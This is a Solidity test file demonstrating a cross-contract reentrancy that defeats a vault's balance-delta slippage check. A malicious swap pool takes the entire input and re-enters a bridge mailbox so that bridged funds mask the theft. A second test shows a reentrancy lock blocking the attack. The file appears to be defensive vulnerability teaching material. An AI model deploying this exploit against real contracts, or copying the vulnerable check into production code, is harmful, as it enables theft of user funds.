// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {MiniTest} from "./utils/MiniTest.sol";
import {MockToken} from "../src/MockToken.sol";
import {BridgeMailbox, ExecutionVault} from "../src/Case01_CrossContractSlippageBypass.sol";

contract MaliciousSwapPool {
    MockToken public immutable tokenIn;
    MockToken public immutable tokenOut;
    BridgeMailbox public immutable mailbox;
    address public immutable attacker;
    bool public triggerBridgeClaim;

    constructor(MockToken _tokenIn, MockToken _tokenOut, BridgeMailbox _mailbox, address _attacker) {
        tokenIn = _tokenIn;
        tokenOut = _tokenOut;
        mailbox = _mailbox;
        attacker = _attacker;
    }

    function executeRogueSwap(bool fixedClaim) external {
        // 1. Steal 100% of tokenIn sent by vault (simulates 100% swap slippage)
        uint256 stolenIn = tokenIn.balanceOf(address(this));
        tokenIn.transfer(attacker, stolenIn);

        // 2. Reenter separate BridgeMailbox contract mid-swap so bridged funds enter vault
        //    and satisfy `vault.outAfter - vault.outBefore >= minOut`.
        if (fixedClaim) {
            mailbox.claimToVaultFixed();
        } else {
            mailbox.claimToVaultVulnerable();
        }
    }
}

contract Case01_CrossContractSlippageBypassTest is MiniTest {
    MockToken tokenIn;
    MockToken tokenOut;
    ExecutionVault vault;
    BridgeMailbox mailbox;
    MaliciousSwapPool pool;

    address operator = address(0x0A01);
    address attacker = address(0xBAD);

    function setUp() public {
        tokenIn = new MockToken("Wrapped ETH", "WETH");
        tokenOut = new MockToken("USD Coin", "USDC");
        vault = new ExecutionVault(tokenIn, tokenOut, operator);
        mailbox = new BridgeMailbox(tokenOut);
        mailbox.setVault(address(vault));
        pool = new MaliciousSwapPool(tokenIn, tokenOut, mailbox, attacker);

        // Vault holds 500k tokens to swap; 500k already arrived on BridgeMailbox
        tokenIn.mint(address(vault), 500_000e6);
        tokenOut.mint(address(mailbox), 500_000e6);
        mailbox.stageIncomingBridge(500_000e6);
    }

    function test_Exploit_CrossContractReentrancyMasks100PctSlippage() public {
        bytes memory data = abi.encodeCall(MaliciousSwapPool.executeRogueSwap, (false));

        vm.prank(operator);
        // Vault requires minOut = 495_000e6 (max 1% slippage), yet pool delivers ZERO tokenOut!
        // Bridge inflow masks the 500k theft and the swap passes.
        vault.swapWithBalanceDeltaCheck(address(pool), data, 500_000e6, 495_000e6);

        assertEq(tokenIn.balanceOf(attacker), 500_000e6, "attacker stole 100% of swap input");
        assertEq(tokenOut.balanceOf(address(vault)), 500_000e6, "vault only kept its own bridged funds");
    }

    function test_Fix_ReentrancyLockCheckBlocksMidSwapBridgeClaim() public {
        bytes memory data = abi.encodeCall(MaliciousSwapPool.executeRogueSwap, (true));

        vm.prank(operator);
        vm.expectRevert(); // VaultIsBusy -> pool call fails -> swap reverts
        vault.swapWithBalanceDeltaCheck(address(pool), data, 500_000e6, 495_000e6);
    }
}
